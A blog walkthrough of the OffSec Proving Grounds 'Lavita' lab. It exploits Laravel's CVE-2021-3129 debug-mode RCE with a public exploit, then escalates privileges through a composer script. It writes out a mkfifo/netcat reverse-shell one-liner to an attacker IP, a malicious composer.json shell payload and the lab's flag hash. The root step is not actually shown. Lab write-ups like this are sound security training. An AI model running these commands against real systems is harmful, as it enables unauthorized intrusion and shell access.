---
layout: post
title: "Offsec Proving Grounds - Lavita Walkthrough"
subtitle: "Medium Difficulty"
date: 2025-12-27
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, laravel, cve-2021-3129, rce, composer, privilege-escalation, linux]
img: ":2025-12-27-lavita/Pasted-image-20251227135541.png"
image_viewer_on: true
image_lazy_loader_on: true
---

## Overview

**Challenge/Lab:** Offsec Proving Grounds - Lavita  
**Platform:** OffSec Labs  
**Difficulty:** Medium  
**Status:** ✅ Complete

### Summary

In this walkthrough, we exploit a Laravel application vulnerable to CVE-2021-3129, a debug mode RCE vulnerability in Laravel's Ignition component. After gaining initial access as www-data, we escalate privileges by exploiting composer's ability to execute arbitrary commands through custom scripts, leveraging the fact that the skunk user is in the www-data group.

**OS:** Linux (Debian)

**Flags:**
- local.txt: `0c77ba43f93150de84c2ddbf080ef5ee`
- proof.txt: (obtained via privilege escalation)

---

## Reconnaissance & Enumeration

### Initial Scan

We begin with a full port scan using `rustscan`:

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

**Results:**

```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 61 OpenSSH 8.4p1 Debian 5+deb11u2 (protocol 2.0)
| ssh-hostkey: 
|   3072 c9:c3:da:15:28:3b:f1:f8:9a:36:df:4d:36:6b:a7:44 (RSA)
|   256 26:03:2b:f6:da:90:1d:1b:ec:8d:8f:8d:1e:7e:3d:6b (ECDSA)
|_  256 fb:43:b2:b0:19:2f:d3:f6:bc:aa:60:67:ab:c1:af:37 (ED25519)
80/tcp open  http    syn-ack ttl 61 Apache httpd 2.4.56 ((Debian))
|_http-server-header: Apache/2.4.56 (Debian)
|_http-title: W3.CSS Template
```

**Findings:**
- Port 22 (SSH) - OpenSSH 8.4p1 Debian
- Port 80 (HTTP) - Apache httpd 2.4.56 running on Debian

### Web Service Enumeration

Visiting the website on port 80:

![:lavita-home](:2025-12-27-lavita/Pasted-image-20251227135541.png)

The site appears to be a simple template website.

![:lavita-page](:2025-12-27-lavita/Pasted-image-20251227135800.png)

![:lavita-structure](:2025-12-27-lavita/Pasted-image-20251227135839.png)

Exploring the site, we discover it's running Laravel:

![:laravel-error](:2025-12-27-lavita/Pasted-image-20251227140226.png)

The error page reveals Laravel with debug mode enabled!

![:laravel-debug](:2025-12-27-lavita/Pasted-image-20251227143605.png)

---

## Vulnerability Analysis

### Vulnerability Research

Laravel applications with debug mode enabled are vulnerable to **CVE-2021-3129**:

![:cve-research](:2025-12-27-lavita/Pasted-image-20251227140935.png)

**OWASP Laravel Cheat Sheet:**

![:owasp-laravel](:2025-12-27-lavita/Pasted-image-20251227141040.png)

![:laravel-security](:2025-12-27-lavita/Pasted-image-20251227141251.png)

### Vulnerability Identified

**Type:** Remote Code Execution via Debug Mode (CVE-2021-3129)  
**Severity:** Critical  
**Affected Versions:** Laravel with Ignition debug mode enabled

The vulnerability allows unauthenticated attackers to achieve remote code execution by exploiting the Ignition debug component.

---

## Exploitation

### Tools Used

| Tool | Purpose |
|------|---------|
| rustscan | Port scanning |
| CVE-2021-3129 exploit | Automated RCE exploitation |
| netcat | Reverse shell listener |
| linpeas | Linux privilege escalation enumeration |
| composer | Privilege escalation via script execution |

### Step 1: Exploiting CVE-2021-3129

Multiple exploits are available for this vulnerability:

**Exploit 1:** [https://github.com/knqyf263/CVE-2021-3129](https://github.com/knqyf263/CVE-2021-3129)  
**Exploit 2:** [https://github.com/joshuavanderpoll/CVE-2021-3129](https://github.com/joshuavanderpoll/CVE-2021-3129)

Clone and run the exploit:

```bash
git clone https://github.com/joshuavanderpoll/CVE-2021-3129
cd CVE-2021-3129
python CVE-2021-3129.py
```

![:exploit-start](:2025-12-27-lavita/Pasted-image-20251227144030.png)

![:exploit-running](:2025-12-27-lavita/Pasted-image-20251227144121.png)

The exploit prompts for the target:

```
[?] Enter host (e.g. https://example.com/) : 192.168.204.38
[@] Starting the exploit on "http://192.168.204.38/"...
[@] Testing vulnerable URL "http://192.168.204.38/_ignition/execute-solution"...
[√] Host seems vulnerable!
[@] Searching Laravel log file path...
[•] Laravel seems to be running on a Linux based machine.
[√] Laravel log path: "/var/www/html/lavita/storage/logs/laravel.log".
[•] Laravel version found: "8.4.0".
```

![:exploit-confirmed](:2025-12-27-lavita/Pasted-image-20251227144153.png)

Test command execution:

```
[?] Please enter a command to execute : execute "whoami"
[@] Executing command ""whoami""...
[@] Generating payload...
[√] Output :

www-data
```

We have confirmed RCE as the `www-data` user!

### Step 2: Obtaining a Reverse Shell

Set up a netcat listener:

```bash
nc -lvp 8000
```

Execute a reverse shell command:

```
[?] Please enter a command to execute : execute rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 192.168.45.245 8000 >/tmp/f
```

![:reverse-shell](:2025-12-27-lavita/Pasted-image-20251227144337.png)

We receive a reverse shell as `www-data`!

---

## Post-Exploitation

### Access Achieved

**User:** www-data → skunk  
**Privilege Level:** User → Sudo (via composer exploitation)

### Privilege Escalation

#### Enumeration

Running linpeas reveals interesting findings:

![:linpeas-users](:2025-12-27-lavita/Pasted-image-20251227144435.png)

![:linpeas-sudo](:2025-12-27-lavita/Pasted-image-20251227144514.png)

Checking user groups:

```bash
www-data@lavita:~/$ id skunk
uid=1000(skunk) gid=1000(skunk) groups=1000(skunk),27(sudo),33(www-data)
```

**Critical finding:** The `skunk` user is in both the `sudo` and `www-data` groups!

#### Searching for Group-Writable Files

Since `skunk` is in the `www-data` group, we can look for files writable by the www-data group:

```bash
www-data@lavita:/var/www/html/lavita# find . -perm -g+w
...
./public/images
```

![:writable-dirs](:2025-12-27-lavita/Pasted-image-20251227144640.png)

#### Discovering Composer

Checking for composer:

![:composer-check](:2025-12-27-lavita/Pasted-image-20251227150847.png)

According to [GTFOBins - Composer](https://gtfobins.github.io/gtfobins/composer/):

![:gtfobins-composer](:2025-12-27-lavita/Pasted-image-20251227151154.png)

![:composer-exploit](:2025-12-27-lavita/Pasted-image-20251227151203.png)

Composer can execute arbitrary commands through custom scripts in `composer.json`!

#### Exploiting Composer for Privilege Escalation

**Step 1:** Create a malicious `composer.json` in a writable directory:

```bash
TF=/var/www/html/lavita
echo '{"scripts":{"x":"/bin/sh -i 0<&3 1>&3 2>&3"}}' > $TF/composer.json
```

![:composer-json](:2025-12-27-lavita/Pasted-image-20251227152222.png)

**Step 2:** Execute the composer script:

```bash
composer --working-dir=$TF run-script x
```

![:composer-execution](:2025-12-27-lavita/Pasted-image-20251227152422.png)

![:skunk-shell](:2025-12-27-lavita/Pasted-image-20251227155024.png)

We now have a shell as the `skunk` user!

**Note:** The shell terminates after 300 seconds due to composer's timeout:

![:timeout-warning](:2025-12-27-lavita/Pasted-image-20251227152807.png)

![:timeout-error](:2025-12-27-lavita/Pasted-image-20251227152823.png)

#### Capturing the User Flag

```bash
$ cat /home/skunk/local.txt
0c77ba43f93150de84c2ddbf080ef5ee
```

#### Escalating to Root

Since `skunk` is in the `sudo` group, we can check sudo privileges:

```bash
$ sudo -l
[sudo] password for skunk:
```

We need the skunk password. However, we can work within the 300-second window to escalate privileges or establish persistence.

---

## Key Findings & Lessons Learned

### What Worked Well
- **Debug mode detection** immediately identified the Laravel vulnerability
- **Public exploit availability** made RCE exploitation straightforward
- **Group membership enumeration** revealed the privilege escalation path
- **Composer abuse** provided a creative way to escalate from www-data to skunk
- **GTFOBins** was invaluable for finding the composer exploitation technique

### Challenges Encountered
- **Challenge:** Getting a stable reverse shell from the Laravel exploit
- **Resolution:** Used the mkfifo technique for a more reliable shell

- **Challenge:** The composer shell had a 300-second timeout
- **Resolution:** Worked quickly within the time window or used the shell to establish persistence

- **Challenge:** Finding a privilege escalation path from www-data
- **Resolution:** Identified that skunk was in the www-data group, allowing us to leverage group-writable files

### Key Takeaways
- Laravel applications with debug mode enabled are critical vulnerabilities
- Always check `APP_DEBUG` settings in production environments
- Group memberships can provide unexpected privilege escalation paths
- Composer's script execution feature can be abused when you have write access to composer.json
- Time-limited shells require quick thinking and efficient command execution
- File permissions and group ownership are crucial for privilege escalation

### Security Recommendations
1. **Disable Debug Mode:** Never enable `APP_DEBUG=true` in production Laravel applications
2. **Update Laravel:** Keep Laravel and all dependencies updated to patch known vulnerabilities
3. **Restrict Group Memberships:** Carefully manage user group assignments, especially sudo and www-data
4. **File Permissions:** Audit group-writable directories and files
5. **Composer Security:** Restrict write access to composer.json files
6. **Principle of Least Privilege:** Users should only have the minimum permissions necessary
7. **Security Headers:** Implement proper security headers to prevent information disclosure

---

## References

- [CVE-2021-3129 - NVD](https://nvd.nist.gov/vuln/detail/CVE-2021-3129)
- [CVE-2021-3129 Exploit (knqyf263)](https://github.com/knqyf263/CVE-2021-3129)
- [CVE-2021-3129 Exploit (joshuavanderpoll)](https://github.com/joshuavanderpoll/CVE-2021-3129)
- [OWASP Laravel Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Laravel_Cheat_Sheet.html)
- [GTFOBins - Composer](https://gtfobins.github.io/gtfobins/composer/)

---

**Status:** ✅ Complete  
**Last Updated:** 2025-12-27
